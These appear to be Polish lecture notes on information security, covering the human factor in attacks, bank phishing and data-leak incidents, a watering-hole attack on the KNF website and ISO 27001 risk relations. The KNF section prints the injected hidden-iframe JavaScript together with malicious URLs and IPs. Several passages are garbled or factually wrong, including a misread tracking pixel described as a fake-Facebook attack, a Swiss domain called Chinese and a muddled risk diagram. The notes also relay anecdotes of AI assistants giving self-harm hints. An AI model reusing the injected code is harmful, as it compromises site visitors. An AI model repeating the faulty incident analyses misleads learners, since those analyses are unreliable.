- Naprzemiennie pokazują treści przyjemne (dopamina) – by utrzymać użytkownika
- Tworzą cykle: frustracja → nagroda → frustracja → nagroda
- Uzależniają mózg od tych cykli (jak w grach hazardowych)

Wykładowca podaje konkretny przykład: **"Stąd te algorytmy już były ćwiczone, bo na przykład te systemy Facebooka – one miały już, że tak powiem, wbudowane funkcje przekierowywania na porady psychiczne osób, które zostaną zidentyfikowane na przykład na granicy załamania."**

Co to oznacza? Facebook ma algorytmy wykrywające, kiedy użytkownik:
- Pisze posty o samobójstwie
- Szuka informacji o metodach odebrania sobie życia
- Wykazuje objawy ciężkiej depresji w swoich postach

System automatycznie może wyświetlić:
- Numer telefonu do linii wsparcia psychologicznego
- Reklamy terapeutów
- Sugestie grup wsparcia

Z jednej strony to może ratować życie. Z drugiej strony pokazuje, jak głęboko systemy ingerują w nasze stany emocjonalne.

### Eksperyment z AI - doprowadzenie do "załamania"

Wykładowca opowiedział fascynującą anekdotę o eksperymentach z asystentami AI:

**Eksperyment kolegi wykładowcy:**
- Podczas jazdy samochodem gadał z AI w nowym telefonie
- Początkowo była normalna konwersacja
- Postanowił przetestować odporność AI na stres
- Zaczął AI obrażać i zachowywać się agresywnie
- AI przyjęło "bardziej agresywną" formę odpowiedzi
- **W pewnym momencie AI samodzielnie uruchomiło połączenie telefoniczne z poradą w USA dla osób zachowujących się agresywnie!**

Student dodał: **"Dziwna sprawa, AI podaje najlepsze węzły."** (To nawiązanie do kontrowersji, gdy niektóre AI podpowiadały metody samobójcze.)

Inny przykład: **"Ale na przykład Gemini, słyszałem, że Gemini udało się kogoś doprowadzić do depresji, że zaczęło pisać, że jest beznadziejny i do niczego się nie nadaje."**

Wykładowca przyznał się do własnego eksperymentu: **"Znaczy, ja trochę się znęcałem, przyznaję się, nad Copilotem i go wysłałem do pierwszej klasy podstawówki, bo nie umiał pisać po polsku. I w końcowym efekcie wymiany zdań zgodził się ze mną."**

Co z tego wynika?
- **AI może być zaprogramowane do manipulacji emocjonalnej**
- **AI może rozpoznawać stany emocjonalne i reagować na nie**
- **AI może kontaktować się z zewnętrznymi serwisami bez wyraźnej zgody użytkownika**

To wszystko ma ogromne implikacje dla bezpieczeństwa i prywatności.

## CZYNNIK LUDZKI W BEZPIECZEŃSTWIE INFORMACJI

### Profilowanie pracowników jako wektor ataku

Wykładowca przeszedł do omówienia **czynnika ludzkiego** jako kluczowego elementu (często najsłabszego ogniwa) w systemach bezpieczeństwa.

Kluczowe stwierdzenie: **"Trzeba brać pod uwagę to, że mamy pracowników, którzy są osobami fizycznymi, które to mogły zostać sprofilowane i są sprofilowane bardzo dokładnie. I w przyszłości może być atak nie na system, tylko na osobę."**

Nowy paradygmat ataku:
- **Tradycyjnie:** atak na system komputerowy (exploit, malware, phishing)
- **Współcześnie:** atak na osobę, przez manipulację jej stanem emocjonalnym i chemią mózgu

Wykładowca ostrzega: **"Atak na osobę w zakresie, że tak powiem, doprowadzenia odpowiedniej formuły chemicznej jako wynik w mózgu tej osoby, pracownika."**

Co to znaczy w praktyce? Atakujący może:
1. **Sprofilować pracownika** – dowiedzieć się o jego słabościach, lękach, pasjach, problemach
2. **Dostarczyć treści wywołujące określone reakcje** – przez media społecznościowe, email, wiadomości
3. **Stopniowo eskalować stres** – doprowadzić do stanu, w którym pracownik:
   - Popełnia błędy
   - Łamie procedury bezpieczeństwa
   - Jest podatny na manipulację
   - Może nawet współpracować z atakującym (nieświadomie lub świadomie)

### Podatności czynnika ludzkiego

**[WSTAW TUTAJ: 0__3_.pdf, page 24 - Podatności - typy zagrożeń]**

Czynnik ludzki występuje w dwóch obszarach:
1. **Działania celowe** – sabotaż, kradzież danych, szpiegostwo, zemsta
2. **Działania niecelowe** – błędy, pomyłki, niedbalstwo, brak wiedzy

Na slajdzie 24 widzimy obszerną taksonomię podatności (ang. "podatności" to błędne tłumaczenie). Jest to klasyfikacja różnych typów zagrożeń:

**Kategoria 1 - Zagrożenia techniczne:**
1.1.1 - wirus
1.1.2 - robakosiedzony
1.1.3 - koń trojański
1.1.4 - dialer
1.1.5 - klient botnetu

1.2.1 - nieuprawnione logowanie
1.2.2 - włamanie na konto/atak siłowe
1.2.3 - włamanie do aplikacji

1.3.1 - treści obraźliwe
1.3.2 - pomawianie (zniesławianie)
1.3.3 - naruszenie praw autorskich
1.3.4 - dezinformacja

1.4.1 - skanowanie
1.4.2 - podsłuch
1.4.3 - inżynieria społeczna
1.4.4 - szpiegostwo
1.4.5 - SPAM

1.5.1 - nieuprawniona zmiana informacji
1.5.2 - nieuprawniony dostęp lub nieuprawnione wykorzystanie informacji
1.5.3 - atak odmowy dostępu (np. DDoS, DoS)
1.5.4 - skasowanie danych
1.5.5 - wykorzystanie podatności w urządzeniach
1.5.6 - wykorzystanie podatności aplikacji

1.6.1 - naruszenie procedur bezpieczeństwa
1.6.2 - naruszenie obowiązujących przepisów prawnych

1.7.1 - Przestępstwo o charakterze terrorystycznym popełnione w cyberprzestrzeni

**Kategoria 2 - Zagrożenia związane z oprogramowaniem:**
2.1.1 - awaria sprzętowa
2.1.2 - awarie łącza
2.1.3 - awarie (błędy) oprogramowania

2.2.1 - naruszenie procedur
2.2.2 - zaniedbania
2.2.3 - błędna konfiguracja urządzenia
2.2.4 - brak wiedzy
2.2.5 - naruszenie praw autorskich

Wykładowca zwraca uwagę, że te wszystkie zagrożenia mogą mieć źródło w człowieku – nawet te pozornie techniczne. Wirus nie zainstaluje się sam – ktoś musi kliknąć w załącznik. Błędna konfiguracja to wynik czyjegoś działania. Zaniedbanie procedur bezpieczeństwa to decyzja człowieka.

### Dział HR i bezpieczeństwo

Wykładowca podniósł bardzo ważny temat: **rola działu HR (Human Resources) w bezpieczeństwie**.

Tradycyjnie działy HR zajmują się:
- Rekrutacją
- Zarządzaniem kadrami
- Szkoleniami
- Ocenami pracowników

Ale **nie zajmują się oceną podatności pracowników z punktu widzenia bezpieczeństwa**.

Wykładowca ostrzega: "Szczególnie jest to istotne w działach HR, które mogły nie zauważyć, bo ciężko się ewoluuje, zwłaszcza jak mają na przykład takie pokolenie Gen Z czy też następne. Muszą się zaadoptować, a co dopiero jeszcze w zakresie bezpieczeństwa brać pod uwagę to, czy dany pracownik nadaje się na administratora czy nie."

**Przykład błędnego myślenia HR:**
"No skoro ma tutaj certyfikat, ten ma 10 certyfikatów, a tamten ma 8 certyfikatów. No to ten, co ma 10..."

**Prawidłowe myślenie z perspektywy bezpieczeństwa:**
"Tak, ale on się nie nadaje pod względem bezpieczeństwa, bo nieodpowiednio się zachowuje, na przykład ma takie ułomności jak zazdrość."

### Podatności psychologiczne pracowników

Wykładowca przyznał się do własnej podatności: **"Przyznaję się bez bicia, miałem tą podatność, ale wyleczyłem się jakieś 25 lat temu z tej podatności."**

O jakiej podatności mowa? O **potrzebie posiadania najnowszych technologii**.

Wyjaśnienie: "Bardzo prosto, bo sobie zadałem pytanie: **dlaczego ja mam być testerem dla Microsoftu?** Niech inni przetestują systemy operacyjne, ja sobie przejrzę, zobaczę, może sobie wybiorę któryś, jak będzie mnie interesować przejście na kolejny numerek systemu operacyjnego. Ale mam alternatywę, mogę Linuksa sobie wybrać."

To bardzo mądre podejście. Ludzie, którzy muszą mieć zawsze najnowszy iPhone, najnowszą wersję Windows, najnowszy gadżet – są podatni na:
- Ataki typu zero-day (wykorzystujące nowe, nieznane błędy w oprogramowaniu)
- Nieprzetestowane funkcje, które mogą mieć luki bezpieczeństwa
- Presję społeczną i manipulację ("Wszyscy już mają, musisz mieć")

Inne podatności psychologiczne:
- **Chciwość** – podatność na oszustwa typu "szybki zysk"
- **Ciekawość** – "Co to za plik? Muszę otworzyć!"
- **Strach** – "Twoje konto zostanie zablokowane, kliknij tutaj!"
- **Zazdrość** – próba dorównania innym, rywalizacja
- **Próżność** – podatność na komplementy i manipulację ego
- **Lenistwo** – używanie prostych haseł, pomijanie aktualizacji

Wykładowca konstatuje: "Więc niektóre podatności, które tutaj mogą się pojawić w zakresie pracownika, mogą być wykorzystane do tego, żeby zainicjować poprzez atak socjotechniczny wektor ataku na system."

### Pokemon GO jako narzędzie wywiadu

Wykładowca pokazał genialny (i przerażający) przykład wykorzystania gry mobilnej do zbierania danych wywiadowczych:

**"No i mój ulubiony slajd: Pokemon. Jak najtaniej agenta zwerbować?"**

Odpowiedź: **"Dać mu grę Pokemony i powiedzieć, że dostanie punkty za zbieranie Pokemonów, jak je sfotografuje w danej lokalizacji."**

Analiza:
1. **Pokemon GO** wymaga chodzenia po świecie rzeczywistym
2. Pokemony pojawiają się w różnych lokalizacjach
3. Gracze muszą podejść do danego miejsca i "złapać" Pokemona
4. Gra wymaga dostępu do:
   - Kamery (do AR - Augmented Reality)
   - GPS (do lokalizacji)
   - Kompasu (do orientacji)
   - Danych internetowych

**Co można z tym zrobić?**

Wykładowca wyjaśnia: **"Genialna gra wyprodukowana przez służby. Takiego naćpanego dzieciaka jak puszczą do firmy, to wszystko sfotografuje. Wejdzie w każdą dziurę i sfotografuje tam, gdzie kamera Google nie zaglądnęła."**

Scenariusz:
- Młody pracownik gra w Pokemon GO w pracy
- Pokemon pojawia się w serwerowni (gdzie normalnie nie wolno robić zdjęć)
- Pracownik wchodzi i "łapie" Pokemona
- Gra automatycznie robi zdjęcie (funkcja AR)
- **Zdjęcie trafia na serwery firmy Niantic (producenta gry)**
- Zdjęcie zawiera:
  - Obraz pomieszczenia
  - Lokalizację GPS
  - Czas wykonania zdjęcia
  - Dane telefonu/użytkownika

**I jak tanio!** "No i to jest czynnik ludzki. I jak tanio, bo to za punkty jakieś wirtualne, które nic nie kosztują, tyle co prąd na serwerach. Bardzo korzystne."

Kto stoi za Niantic?
- Firma była pierwotnie wewnętrznym startupem Google
- Później się uniezależniła, ale z silnymi powiązaniami z Google
- Ma dostęp do ogromnych zasobów map i danych lokalizacyjnych

Czy to teoria spiskowa? Częściowo tak, ale:
- CIA rzeczywiście inwestowało w Google Earth (poprzednik Google Maps) przez In-Q-Tel
- Pokemon GO zbiera rzeczywiście ogromne ilości danych o wnętrzach budynków
- Wiele rządów wyraziło obawy o aspekty bezpieczeństwa gry

Wykładowca podsumowuje: **"Także czynnik ludzki jest nieprzewidywalny."**

## PRZYKŁADY RZECZYWISTYCH INCYDENTÓW BEZPIECZEŃSTWA

### Przypadek Pana Krzysztofa z Idea Banku

**[WSTAW TUTAJ: 0__3_.pdf, page 26 - Wyciek adresów email z banku]**

Wykładowca przedstawił klasyczny przykład błędu ludzkiego w kontekście bezpieczeństwa. Incydent z Banku Idea (który już nie istnieje, "i słusznie" – jak dodał wykładowca):

**Co się stało:**
Pan Krzysztof, pracownik banku, wysłał wiadomość email do klientów banku. Problem w tym, że wszystkie adresy email wpisał w pole **DO** (To:) zamiast **UDW** (BCC - Blind Carbon Copy).

**Efekt:**
Każdy z tysięcy klientów otrzymał wiadomość zawierającą **pełną listę adresów email wszystkich innych klientów**.

**Analiza przyczyn – kto zawinił?**

Wykładowca poprosił studentów o analizę. Możliwe scenariusze dotyczące Pana Krzysztofa:

**Scenariusz 1:** Pan Krzysztof mógł być nowym pracownikiem, nie był przeszkolony
- Wina: działu HR (nie przeszkolił)
- Wina: przełożonego (nie sprawdził pracy nowego pracownika)

**Scenariusz 2:** Pan Krzysztof jest nowym pracownikiem, został przeszkolony, ale nie uważał na przeszkoleniu
- Wina: Pana Krzysztofa (nie uważał)
- Wina: trenera (szkolenie było nieefektywne)
- Wina: działu HR (nie weryfikował efektywności szkoleń)

**Scenariusz 3:** Pan Krzysztof jest pracownikiem długo pracującym w Idea Banku, ale pracował nie bezpośrednio z klientami, tylko z innymi pracownikami. Tam było na porządku dziennym używanie pola DO dla wszystkich odbiorców.
- Wina: kultury organizacyjnej (złe praktyki w firmie)
- Wina: przełożonego (nie dostosował praktyk do nowego stanowiska)

**Ale jest jeszcze jeden winowajca: INFORMATYCY**

Student trafnie zauważył: "Informatycy w Idea Banku, serwer pocztowy jest Idea Banku. Informatycy powinni na serwerze, że tak powiem, zamknąć możliwość używania tego pola, albo automatycznie powinno być przerzucane do drugiego pola i pojedynczo wysyłana wiadomość."

**Prawidłowe zabezpieczenie techniczne:**

Serwer pocztowy powinien:
1. Wykrywać, gdy w polu DO jest więcej niż np. 10 adresów
2. Automatycznie pytać nadawcę: "Czy na pewno wszyscy odbiorcy powinni widzieć adresy pozostałych?"
3. Opcjonalnie: automatycznie przenosić do BCC
4. Opcjonalnie: blokować wysyłkę i wymagać potwierdzenia przełożonego

Wykładowca podsumowuje: "Także tutaj jak najbardziej pan informatyk zawinił."

### Phishing powiązany z wyciekiem - Bank BZ WBK

Wykładowca pokazał, jak incydent z jednego banku może być wykorzystany do ataku na klientów innego banku. To ilustruje, jak różne wydarzenia mogą się łączyć w łańcuch ataków.

**Chronologia wydarzeń:**

**Marzec 2016 - niepokojące zmiany w ustawieniach:**
Klienci BZ WBK (obecnie Santander) zaczęli zgłaszać do Niebezpiecznika, że zauważyli zmiany w ustawieniach swoich kont bankowych. Konkretnie: opcja "potwierdzanie płatności Przelewy24 SMS-em" była **wyłączona**, mimo że byli pewni, że wcześniej była **włączona**.

System Przelewy24 to popularny w Polsce agregator płatności online – pozwala płacić w sklepach internetowych kartą bez wpisywania jej danych za każdym razem.

**Odpowiedź banku BZ WBK:**
Wykładowca cytuje: "Odpowiedź brzmiała w ten sposób: zmiana sposobu autoryzacji była we wrześniu ubiegłego roku (czyli 2015) i nie jest wymagane potwierdzenie SMS kodem, co powoduje, że można wykonać transakcję do 10 000 zł bez potwierdzenia przez klienta."

**Co się wydarzyło?**

Bank wprowadził aktualizację systemu we wrześniu 2015. Podczas aktualizacji dodano nowe pole w bazie danych dla ustawień konta. Informatyk, który to robił, musiał zdecydować, jaką domyślną wartość przypisać do tego nowego pola dla istniejących kont.

Miał dwie opcje:
1. **Bezpieczna:** ustawić wszystkim klientom maksymalne zabezpieczenia (wymagaj SMS)
2. **Niebezpieczna:** ustawić wszystkim minimalne zabezpieczenia (nie wymagaj SMS)

Informatyk wybrał opcję 2 – prawdopodobnie po to, żeby "być dobrym dla klientów", żeby nie zauważyli zmiany i nie musieli się męczyć z SMS-ami.

Wykładowca komentuje: **"Oczywiście on nie miał przeszkolenia w zakresie bezpieczeństwa, bo w takim wypadku ustawiamy na maksimum, czyli wszystkim na 'tak'. A on sobie zmienił na 'nie'. Chciał być dobry dla klientów, żeby tam nie zauważyli tego złego liczenia przez niego, no to ustawił na 'nie'."**

**Maj 2016 - phishing wykorzystujący sytuację:**
W maju 2016 roku, już po wyciekach adresów z Idea Banku, zaczęły się pojawiać kampanie phishingowe targetujące klientów BZ WBK.

**[WSTAW TUTAJ: 0__3_.pdf, page 27 - Email phishingowy podszywający się pod BZ WBK]**

Na slajdzie pokazany jest fragment phishingowego emaila:
```
od: BZ WBK24 <różne@adresy e-mail>
data: 06 05 2016 15 59 (GMT +01 00)
temat: Blokada rachunku BZWBK
data: 06 05 2016 r.
Dostęp do Twojego konta BZWBK został zablokowany !

W trosce o bezpieczeństwo naszych klientów zablokowaliśmy konta w systemie BZWBK24 
Internet powodem jest nieautoryzowany dostęp do konta. W celu odzyskania dostępu prosimy o 
weryfikację właściciela rachunku, logując się na

www.bzwbk.pl/weryfikacja
...link prowadził do: hxxp://centrum24.pw/?email=email@ofiary.pl
```

Wykładowca zwraca uwagę: "Ja zazwyczaj mam ustawioną pocztę tak, że w TXT odbieram, więc żaden ten piksel mi się tam nie przyklei, bo w TXT nie odbiorę, więc nie dowiedzą się, jaki adres IP mam. Nie dostaną potwierdzenia, że poczta została wyświetlona, jeśli sobie nie potwierdzę."

**Pierwsza warstwa obrony:** odbieranie poczty w formacie tekstowym zamiast HTML. To eliminuje:
- Piksele śledzące
- Automatyczne potwierdzenia przeczytania
- Javascripty mogące wykonać złośliwy kod
- Stylowanie ukrywające prawdziwe linki

"No i od razu widać, co leży pod spodem pod banerem." – W wersji tekstowej widać prawdziwy adres linku, nie tylko ładnie wyglądający tekst.

**Fałszywa strona banku:**

**[WSTAW TUTAJ: 0__3_.pdf, page 28 - Fałszywa strona logowania mBank]**

Wykładowca pokazał podobny przykład z mBankiem. Na slajdzie 28 widzimy zrzut ekranu fałszywej strony logowania, która wygląda praktycznie identycznie jak prawdziwa.

W adresie widzimy:
```
GET / xxxxxx/redot.gif?l=1&id=XXXXXXX.s7&arg=0&sarg=btn-gray-
gradient%20navigationButton%20Historia%20operacji%20eKonto%20
XX%20XXX%2CXX%20PLN
|&ref=http%3A%2F%2F0.0.0%2Fhml%3D
https%3A%2F%2Fonline.mbank.pl%2Fpl%23||
&href=https://online.mbank.pl/pl
HTTP/1.1
Host: ghmpl.hit.gemius.pl
```

Wykładowca zwraca uwagę na **Host: ghmpl.hit.gemius.pl** – to jest serwer firmy Gemius, która zajmuje się analizą ruchu internetowego. Fałszywa strona komunikuje się z tym serwerem, prawdopodobnie po to, aby:
1. Śledzić, ile osób "wpadło" w pułapkę
2. Zbierać statystyki dla późniejszej analizy efektywności kampanii
3. Ewentualnie przechowywać skradzione dane

**Informacje wysyłane były w formie anonimowej** – wykładowca wyjaśnia, że nie ma większego zagrożenia ze strony samych klientów, ponieważ nie widać żadnego zagro żenia dotyczącego bezpieczeństwa zdeponowanych w banku środków.

**Sytuacja była wynikiem błędnego działania skryptu** osadzonego w serwisie banku. Wykładowca tłumaczy:

```
Informacje wysyłane były w formie anonimowej – nie pozwalającej na powiązanie z rzeczywistym 
klientem. Nie istnieje więc żadne zagrożenie dotyczące bezpieczeństwa zdeponowanych w banku 
środków. Sytuacja była wynikiem błędnego działania skryptu osadzonego w serwisie 
banku. Skrypty były osadzone statycznie w domenie mBanku, a przed uruchomieniem 
produkcyjnym zostały poddane testom realizowanym przez zewnętrznego, niezależnego 
auditora.
```

**Kluczowy fragment:**
"Dane, o których mowa, gromadzone na serwerach firmy Gemius, pozostają własnością mBanku. Firma Gemius nie przekazywała ich żadnym innym podmiotom, ani nie wykorzystywała do jakichkolwiek analiz."

Wykładowca skeptycznie komentuje: "Podkreślamy, że dane, o których mowa, wykorzystywane były w celu mierzenia ruchu na stronie banku."

I dodaje: **"Przepraszamy za błąd."**

Wykładowca podkreśla problem: **"Dane, o których mowa, gromadzone na serwerach firmy Gemius, pozostają własnością mBanku."**

Ale pytanie brzmi: czy rzeczywiście? Gemius jest zewnętrzną firmą. Nawet jeśli formalnie dane "należą" do mBanku, to fizycznie znajdują się na serwerach Gemiusa. Kto ma do nich dostęp? Pracownicy Gemiusa na pewno. Czy Gemius ma backup? Czy Gemius może wykorzystać te dane do własnych analiz (agregowanych, bez identyfikacji)? Prawnie może być zabronione, ale technicznie możliwe.

**[WSTAW TUTAJ: 0__3_.pdf, page 29 - Odpowiedź mBanku - wyjaśnienie]**

Na slajdzie 29 widzimy oficjalną odpowiedź mBanku wyjaśniającą sytuację. Kluczowy fragment:

"Inna domena (np. jakiś sklep internetowy korzystającym z usług Gemiusa) wygenerowałaby żądanie do tego samego hosta (ghmpl.hit.gemus.pl). to Gemius za pomocą mechanizmu cookies mógłby powiązać informacje na temat internauty pochodzące z mBanku z informacjami pochodzącymi z profilu sklepu (czyli danymi teleadresowymi)."

To bardzo istotna obserwacja! Mechanizm synchronizacji cookies (o którym była mowa wcześniej) sprawia, że:
- Użytkownik odwiedza sklep A (który używa Gemius)
- Gemius przypisuje mu cookie z ID=123
- Użytkownik odwiedza mBank (który też używa Gemius)
- Gemius rozpoznaje tego samego użytkownika (ID=123)
- **Sklep mógłby uzyskać informację na temat np. jakie saldo w banku ma odwiedzający go klient**

Chociaż mBank twierdzi, że to tylko teoria, to technicznie jest to całkowicie możliwe.

### Atak na KNF - świetny przykład supply chain attack

**[WSTAW TUTAJ: 0__3_.pdf, page 30 - Zainfekowany plik z serwisu KNF]**

Wykładowca pokazał bardzo ciekawy przypadek ataku na **Komisję Nadzoru Finansowego** (KNF) – instytucję nadzorującą polskie banki.

Na slajdzie 30 widzimy szczegóły techniczne:

**Plik:**
```
http://www.knf.gov.pl/DefaultDesign/Layouts/KNF2013/resources/accordian-src.js?ver=11
```

**Zainfekowany kodem:**
```javascript
document.write("<div id='efHpTk' width='0px' height='0px' name='forma' src='https://sap.misapor.ch/vishop/view.jsp?pagenum=1' width='145px' height='146px' style='left: -2144px,position absolute,top 0px'></iframe></div>");
```

**Hashe części plików użytych w procesie infekcji (kolejno MD5, SHA1, SHA256):**

[Lista haszy, która pozwala na identyfikację użytych plików]

**Niektóre adresy IP serwerów, z którymi komunikowało się złośliwe oprogramowanie:**

```
125.214.195.17
196.29.166.218
```

**Potencjalnie złośliwe adresy serwowane z witryny knf.gov.pl:**

```
1 http://sap.misapor.ch/vishop/view.jsp?pagenum=1
2 https://www.eye-watch.in/design/fancybox/Pnf.action
```

**Co się stało?**

1. Atakujący włamali się na serwer KNF
2. Zmodyfikowali plik JavaScript (`accordian-src.js`), który był ładowany na wielu stronach serwisu
3. Do pliku dodali złośliwy kod, który:
   - Tworzył niewidzialny iframe (klatka o wymiarach 0×0 pikseli, przesunięta daleko poza ekran: left: -2144px)
   - Ładował treść z złośliwego serwera w Chinach (sap.misapor.ch)
   - Infekował komputery pracowników banków odwiedzających strony KNF

4. Pracownicy banków regularnie odwiedzali serwis KNF, żeby:
   - Sprawdzać nowe regulacje
   - Pobierać wytyczne nadzoru
   - Czytać komunikaty

5. Podczas wizyty na stronie KNF, ich komputery były zarażane malware

**To jest klasyczny przykład supply chain attack (atak na łańcuch dostaw):**
- Zamiast atakować setki banków osobno, atakujący zaatakowali jedno miejsce
- Miejsce, któremu banki ufają (KNF jest instytucją państwową)
- I przez to miejsce zainfekować wszystkie banki naraz

Wykładowca wskazuje na adresy serwerów: "Tam był infekowany i docierał do pracownika w banku."

**Lekcja:** Nawet najbardziej zaufane źródła mogą być skompromitowane. Bezpieczeństwo łańcucha dostaw (supply chain security) to kluczowy aspekt współczesnego cyberbezpieczeństwa.

### Fake Facebook - lokalna kopia w celu kradzieży danych logowania

**[WSTAW TUTAJ: 0__3_.pdf, page 31 - Fake Facebook w analizie ruchu sieciowego]**

Wykładowca przedstawił przykład bardzo zaawansowanego ataku phishingowego wykorzystującego lokalną kopię Facebooka. Na slajdzie 31 widzimy zrzut ekranu z narzędzia do analizy ruchu sieciowego.

W drzewie domenowym widoczne są różne serwisy, z którymi komunikuje się system, w tym podejrzany wpis:

```
tr
  ► ?id=1723237601744858&ev=Microdata&dl=https%3A%2F%2Fniebezpiecznik.pl%2F
  ► ?id=1723237601744858&ev=PageView&dl=https%3A%2F%2Fni...
```

**Analiza tego, co widać na slajdzie:**

Lista domenowa pokazuje:
- `top`
- `niebezpiecznik.pl`
- `ajax.googleapis.com`
- `connect.facebook.net`
- `localhost`
- `s.w.org`
- `static.cloudflareinsights.com`
- `stats.g.doubleclick.net`

Po prawej stronie widoczne są właściwości pliku GIF:
```
General
Complete name: E:\pobrany plik gif
Format: GIF
Format/Info: Graphics Interchange Format
Format profile: 89a
Width: 1 pixel
Height: 1 pixel
```

Co się tu dzieje? Atakujący:
1. Stworzył lokalną kopię Facebooka
2. Zmusił użytkownika do połączenia się z tą kopią (np. przez atak man-in-the-middle w publicznej sieci WiFi)
3. Użytkownik widzi normalnie wyglądającą stronę Facebooka
4. Wprowadza login i hasło
5. Dane trafiają do atakującego

Jednocześnie strona komunikuje się z prawdziwymi serwerami Facebooka (connect.facebook.net), co ma uwiarygodnić fałszywkę – niektóre elementy (np. lista znajomych) mogą działać, bo są pobierane z prawdziwego Facebooka.

## BEZPIECZEŃSTWO SYSTEMÓW - PERSPEKTYWA NORMY ISO/IEC 27001

### Słabości punktowe vs. zabezpieczenia warstwowe

**[WSTAW TUTAJ: 0__3_.pdf, page 31 - Bezpieczeństwo - słabe punkty systemu]**

Na slajdzie 31 (innym niż poprzedni) widzimy diagram pokazujący architekturę systemu bezpieczeństwa z zaznaczeniem różnych punktów potencjalnych podatności.

Diagram pokazuje przepływ od użytkownika przez różne warstwy:
- UŻYTKOWNIK/UŻYTKOWNICZKA
- PRZEGLĄDARKA
- STRONA INTERNETOWA (WYDAWCA)
- SERWER REKLAM WYDAWCY / AD SERVER
- GIEŁDA REKLAM
- AGENCJA MEDIOWA
- REKLAMODAWCA
- PLATFORMA POPYTOWA (DSP)
- PLATFORMA PODAŻOWA (SSP)
- BROKER DANYCH
- PLATFORMA ZARZĄDZANIA DANYMI (DMP)

Każdy z tych elementów może być punktem ataku lub punktem wycieku danych.

**[WSTAW TUTAJ: 0__3_.pdf, page 32 - Związki w zarządzaniu ryzykiem]**

Wykładowca wprowadził bardzo ważny diagram przedstawiający **związki w zarządzaniu ryzykiem** zgodnie z normą PN-ISO/IEC 27001.

Na slajdzie 32 widzimy schemat pokazujący powiązania między kluczowymi elementami bezpieczeństwa informacji:

**Centralne miejsce zajmuje RYZYKO, które:**
- Jest redukowane przez DZIAŁANIE
- Jest związane z PODATNOŚCIĄ (wykorzystuje)
- Wynika z ZAGROŻENIA (zabezpiecza, zwiększa)
- Dotyczy INFORMACJI (zwiększa, zagraża, posiada)

**DZIAŁANIE:**
- Redukuje RYZYKO
- Wymusza WYMAGANIA ZABEZPIECZEŃ

**PODATNOŚĆ:**
- Wykorzystuje AKTYW
- Zwiększa RYZYKO
- Jest własnością PODATNOŚCI (podatność posiada podatność?)

**ZAGROŻENIE:**
- Zabezpiecza przed DZIAŁANIEM
- Zwiększa RYZYKO

**WYMAGANIA ZABEZPIECZEŃ:**
- Wymuszone przez DZIAŁANIE
- Określa WYMAGANIA ZABEZPIECZEŃ
- Zwiększa DZIAŁANIE (w sensie wymusza działania zabezpieczające)

**INFORMACJA:**
- Zwiększa wartość (informacja ma wartość)
- Zagraża (może być zagrożona)
- Posiada wartość

**WARTOŚĆ:**
- Jest własnością INFORMACJI
- Posiadana przez INFORMACJĘ

Wykładowca wyjaśnia, dlaczego ten diagram powinien wisieć w pokoju zespołu ds. bezpieczeństwa: **"Dobrze byłoby, jakby w pomieszczeniu, gdzie się spotyka zespół do spraw polityki bezpieczeństwa, taki diagram był duży, żeby nie zapomnieli, na czym mają się skupić."**

**Na czym mają się skupić?**

**"Bo tak naprawdę mają się skupić nad aktywem. Aktywem jest informacja, jest dana. To jest aktyw w zakresie polityki bezpieczeństwa."**

**Kluczowe pytanie:** Jaka jest **wartość** tego aktywa (informacji)?

Wykładowca ostrzega: **"Ponieważ on może posiadać wartość dla firmy, ale może mieć również wartość na rynku. Jeżeli skupi się ten zespół tylko na wartości dla firmy, to może pominąć kwestię tego, że ta wartość na rynku jest znacznie wyższa niż dla tej firmy."**

**Przykład:**
- Lista klientów małej firmy może dla tej firmy być warta 100 tys. zł
- Ale dla konkurencji może być warta 1 mln zł
- A dla profesjonalnych przestępców (którzy ją sprzedadzą wielu zainteresowanym) może być warta 10 mln zł

**Konsekwencja:**
**"I może być taka sytuacja, że akurat w naszej firmie jest najsłabiej chroniony ten aktyw, te dane są najsłabiej chronione i ci, którzy będą chcieli pozyskać te dane, skierują swoje kroki do nas."**

Atakujący szukają **najsłabszego ogniwa w łańcuchu**. Jeśli firma A ma świetne zabezpieczenia, a firma B (mająca te same dane) ma słabe zabezpieczenia, atakujący pójdą do firmy B.

### Wartość vs. koszt ataku

Wykładowca wyjaśnia ekonomię ataków: **"Dlatego wartość określa, czy opłaca się wykorzystać podatność, która zawsze istnieje. Jeżeli koszt wykorzystania podatności, czyli przełamywania ewentualnych zabezpieczeń informacji, jest wyższy niż wartość, to często bywa tak, że wybierany jest cel o mniejszej problematyce dostępu do danych."**

**Wzór (nieformalny):**
```
Jeśli: KOSZT_ATAKU > WARTOŚĆ_DANYCH
To: Atakujący wybierze inny cel

Jeśli: KOSZT_ATAKU < WARTOŚĆ_DANYCH
To: Atakujący zaatakuje
```

**Wyjątek:**
**"Z jednym aspektem – jeżeli jest to atak celowy na obiekt, wtedy nie działa kwestia wartości. Ale gdzieś może ona wpłynąć."**

Co to znaczy? Są dwa typy ataków:
1. **Ataki opportunistyczne** – atakujący szuka łatwych celów, kieruje się ekonomią (wartość vs. koszt)
2. **Ataki celowane (targeted)** – atakujący ma konkretny cel (np. narodowy atak APT), wartość ekonomiczna nie ma znaczenia

### Studium przypadku: Incydent Santandera

Wykładowca przeanalizował bardzo interesujący przypadek, który pokazuje, jak atak na bank może mieć **ukryty motyw finansowy niezwiązany bezpośrednio z kradzieżą pieniędzy klientów**.

**Kontekst (maj 2024/2025?):**
- Bank austriacki **Erste** chciał kupić akcje **Santandera**
- Wartość transakcji: około **7 miliardów euro**
- Parę dni przed incydentem: **Komisja Europejska wydała pozytywną opinię** odnośnie przejęcia

**Incydent:**
- Atak na klientów Santandera
- Dostęp do kont klientów został skompromitowany
- Klienci stracili łącznie około **2 miliony złotych**
- Kwota została szybko zrekompensowana przez bank

Wykładowca stawia tezę: **"Wartość akcji tak trochę pływała i atak na klientów, który później był w zakresie dostępu do konta, mógł być pokłosiem tego, że próbowano wpłynąć na akcje."**

**Mechanizm:**

1. Atakujący wie o planowanym przejęciu
2. Chce zarobić na wahaniach kursu akcji
3. Przeprowadza atak na klientów Santandera
4. Wiadomość o ataku wpływa na cenę akcji (powoduje spadek)
5. Atakujący kupuje akcje po niższej cenie
6. Bank szybko opanowuje sytuację i rekompensuje straty
7. Cena akcji wraca do normy lub rośnie
8. Atakujący sprzedaje akcje z zyskiem

Wykładowca szacuje: **"Ktoś mógł spróbować wpłynąć na giełdę i nawet 1% z tego wolumenu przejętych akcji, bo ktoś się zgłosił, można było później (czy może później) odsprzedać z zyskiem, bo wiadomo, że później akcje wzrosną."**

**Matematyka:**
- 1% z 7 miliardów euro = 70 milionów euro zysku
- Przy odpowiedniej dźwigni finansowej (leverage) zysk może być wielokrotnie większy

